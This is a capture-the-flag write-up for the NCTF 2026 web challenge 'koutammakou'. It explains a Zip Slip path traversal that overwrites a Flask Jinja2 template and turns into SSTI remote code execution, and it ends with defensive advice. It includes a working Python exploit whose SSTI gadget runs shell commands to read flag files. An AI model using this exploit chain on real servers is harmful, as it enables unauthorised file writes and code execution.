---
title: "NCTF 2026: koutammakou (Zip Slip to template overwrite to SSTI/RCE)"
description: "A booby-trapped ZIP archive overwrites a template, and the template runs code."
date: 2026-11-30 09:20:00 +0000
categories: [Writeups, NCTF 2026]
hidden: true
tags: [ctf, nctf, web]
---

## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | NCTF 2026 (Togo National CTF) |
| **Category** | Web |
| **Flag** | `NCTF{345d80c1ed14ab153423efa8}` |
| **Solved By** | **5KY11D01** |

---

![koutammakou: overview](/assets/img/posts/nctf/nctf-koutammakou-01-brief.svg){: .shadow .rounded-10 }


### koutammakou write-up

"koutammakou" is a file-sharing service: it accepts a **ZIP archive**, extracts it, and serves the extracted files. The flag is on the server.

Entry points: `POST /api/upload` (multipart, field `file`) extracts into `/app/uploads/<id>/` and serves through `/uploads/<id>/<name>`; `GET /`.

#### Understanding the flaw (Zip Slip)

A ZIP archive can contain entries whose **name contains `../`**. If the extraction code naively does "destination folder + entry name" without normalizing or validating, an entry named `../../templates/index.html` is written **outside** the extraction folder. This is **Zip Slip**: an **arbitrary file write**.

Confirmation and mapping:

- an entry `../MARK0.txt` lands in `/app/uploads/MARK0.txt` (readable at `/uploads/MARK0.txt`);
- from `/app/uploads/<id>/`, climbing `../../` reaches `/app/` (the Flask app root: `templates/`, `static/`, `app.py`);
- note: a ZIP of **symlinks** gives nothing here, because `zipfile` (Python) materializes the link as a **text file** holding the target path, not its content.

#### Exploitation: template overwrite + SSTI

The Flask app renders `templates/index.html` with Jinja2. By **overwriting** that template with an **SSTI** (Server-Side Template Injection) payload, we gain code execution on the next `GET /`.

{% raw %}
```python
import zipfile, io, requests
BASE="https://<instance>"
payload = (
  "<!DOCTYPE html><html><head><title>Koutammakou</title></head><body>\n"
  "FLAG1:[{{ cycler.__init__.__globals__.os.popen('cat /app/flag.txt').read() }}]\n"
  "FLAG2:[{{ cycler.__init__.__globals__.os.popen('cat /flags/flag.txt').read() }}]\n"
  "FIND:[{{ cycler.__init__.__globals__.os.popen('find / -iname flag* 2>/dev/null').read() }}]\n"
  "</body></html>")
buf=io.BytesIO()
z=zipfile.ZipFile(buf,'w',zipfile.ZIP_DEFLATED)
z.writestr('../../templates/index.html', payload)   # <-- Zip Slip
z.writestr('readme.txt','hi')
z.close()
requests.post(f"{BASE}/api/upload",
              files={'file':('x.zip', buf.getvalue(), 'application/zip')})
print(requests.get(f"{BASE}/").text)                 # triggers the SSTI
```
{% endraw %}

The gadget `cycler.__init__.__globals__.os.popen(...)` grabs the `os` module from the globals of a built-in Jinja object, then runs a shell command. The `find` reveals that the flag is in **`/flags/flag.txt`** (`/app/flag.txt` was empty).

#### The logic behind the challenge

The challenge chains **two flaws** to go from a simple upload to code execution, which is typical of real scenarios. The first, **Zip Slip**, exploits a developer's wrong assumption: "a file name in a ZIP is just a name". In reality it is **attacker-controlled data** that can contain traversal sequences. That gives an **arbitrary write**. The second, **SSTI**, turns that write into **RCE**: because the application trusts the content of its templates (legitimately, since they are supposed to come from the developer), overwriting a template amounts to injecting server-side code. The moral: a "file write" primitive is almost always equivalent to code execution if the attacker can target an interpreted file (template, `.py`, `.htaccess`, cron job, SSH key, and so on).

#### How to defend against it

On extraction, **never blindly concatenate** the entry name: normalize the path (`os.path.realpath`) and **check it stays inside** the target folder (`dest`), reject any entry containing `..`, absolute paths, and symlinks. In Python: reject if `not os.path.realpath(os.path.join(dest, name)).startswith(os.path.realpath(dest)+os.sep)`. Ideally, extract into an **isolated throwaway directory** with no write access to the app code, and serve files from **dedicated storage** (outside `/app`). Against SSTI, never render user-origin content as a template: use a Jinja **sandbox** (`SandboxedEnvironment`) and treat uploads as **static data** (downloaded, never interpreted). Finally, **least privilege** (non-root process, read-only filesystem except the uploads folder) strongly limits the impact even if an arbitrary write happens.


![koutammakou: exploit run](/assets/img/posts/nctf/nctf-koutammakou-02-run.svg){: .shadow .rounded-10 }

---

*Challenge solved by **5KY11D01***
